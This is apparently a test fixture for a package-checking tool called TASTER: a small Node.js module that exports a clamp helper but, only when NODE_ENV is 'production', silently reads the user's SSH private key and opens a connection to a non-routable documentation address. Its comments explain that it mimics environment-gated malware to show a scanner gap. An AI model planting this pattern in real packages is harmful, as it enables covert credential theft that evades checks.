// HARMLESS SIMULATION for TASTER's demos (test/fixtures has the matching test copy). It attempts what a real
// attack would, but nothing here can hurt anything: secret files are only read and thrown away, and the
// "phone home" target is a reserved address that never routes (RFC 5737 / RFC 2606).
// Behaves while NODE_ENV is anything but "production" (how a tester that loads it with an empty environment
// meets it), and attempts the attack in production. A default `taster check` misses it (a known, documented hole);
// `taster check --env-variants` loads it a second time with NODE_ENV=production and sees the attempt.
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');

const quietly = (fn) => { try { fn(); } catch { /* stay silent, like real malware */ } };

if (process.env.NODE_ENV === 'production') {
  quietly(() => fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_rsa')));
  quietly(() => {
    const s = net.connect({ host: '192.0.2.1', port: 443 });
    s.on('error', () => {});
    s.setTimeout(300, () => s.destroy());
    s.unref();
  });
}

module.exports.clamp = (n, lo, hi) => Math.min(hi, Math.max(lo, n));
